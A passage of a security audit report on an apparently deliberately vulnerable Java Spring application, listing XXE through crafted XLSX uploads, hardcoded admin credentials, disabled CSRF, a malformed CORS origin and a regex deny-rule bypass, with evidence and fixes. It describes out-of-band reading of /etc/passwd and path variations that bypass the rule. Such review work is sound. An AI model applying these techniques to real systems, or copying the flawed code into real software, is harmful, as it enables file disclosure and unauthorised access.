- **Explanation**: The endpoint parses a fully attacker-controlled uploaded file with `XSSFWorkbook`, which internally parses the OOXML package XML parts (e.g. `[Content_Types].xml`) with an XML parser that does not disable external entities in POI ≤ 3.14 (the comment itself states ≤ 3.10 is XXE-vulnerable and ≤ 3.14 has a DoS issue, recommending ≥ 3.15). An attacker crafts a malicious `.xlsx` containing external entity definitions, achieving out-of-band file read (`file:///etc/passwd` exfiltrated via attacker-controlled HTTP/FTP) and internal SSRF. Even on patched POI versions the code performs no hardening, so security depends entirely on the dependency version; additionally older POI is subject to XML entity-expansion DoS (zip bomb / billion laughs) crashing the service.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) via malicious XLSX upload
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The com.monitorjbl.xlsx StreamingReader versions prior to 2.1.0 parse the XLSX file's internal XML (e.g. `xl/workbook.xml`) without disabling external entity resolution. An attacker uploads a crafted XLSX containing a DTD with an external entity (file:// read or http:// SSRF-style OOB); the parser resolves it, allowing local file disclosure (e.g. /etc/passwd or application secrets) or internal network requests. Fix: upgrade xlsx-streamer to 2.1.0+ or configure an XML parser factory with external entities disabled.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded plaintext credentials in in-memory authentication
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:112-114`
- **CWE**: CWE-798
- **Evidence**:
```java
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Usernames and passwords are hardcoded in source. Anyone with access to the code/repository (or decompiled artifacts) obtains valid admin credentials. Passwords are also stored/compared in plaintext with no `PasswordEncoder`, so if this build runs on a Spring Security version that accepts it, no hashing/salting is applied and credentials are trivially recoverable.

### [MEDIUM] CSRF protection disabled by default and per-method opt-in
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:32,53-55`
- **CWE**: CWE-352
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: The field default is `false` (and `@Value` has no default fallback, so a missing property leaves it `false`). The matcher returns `false` for every request, completely disabling CSRF token validation for all state-changing requests. An attacker can forge cross-site POSTs against any authenticated user (the `csrfExcludeUrl` list further widens this when enabled).

### [MEDIUM] Invalid/misconfigured CORS allowed origin allows credentials cross-origin
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:97,101-102`
- **CWE**: CWE-942
- **Evidence**:
```java
allowOrigins.add("joychou.org");
...
configuration.setAllowedOrigins(allowOrigins);
configuration.setAllowCredentials(true);
```
- **Explanation**: `"joychou.org"` is not a valid origin (missing scheme); depending on the Spring Security version's origin comparison this entry never matches as intended, or is treated permissively — while `setAllowCredentials(true)` is enabled. Combined with `GET`/`POST` being allowed, a mis-matched origin check with credentials enabled would let attacker-controlled sites read authenticated responses. Only exact origins (`https://joychou.org`) should be whitelisted.

### [LOW] Regex access rule can be bypassed by path variations (CVE-2022-22978 pattern)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-863
- **Evidence**:
```java
.regexMatchers("/black_path.*").denyAll()
```
- **Explanation**: The regex does not anchor the end and relies on exact prefix matching; URL-encoded characters, double slashes (`//black_path`), or trailing variations handled differently by the servlet container vs. the matcher can bypass the deny rule (the same pattern class as CVE-2022-22978, which the comment itself references). Requests reach the protected handler when normalization differs between matcher and dispatcher.

## src/main/resources/logback-online.xml

_No vulnerabilities found._
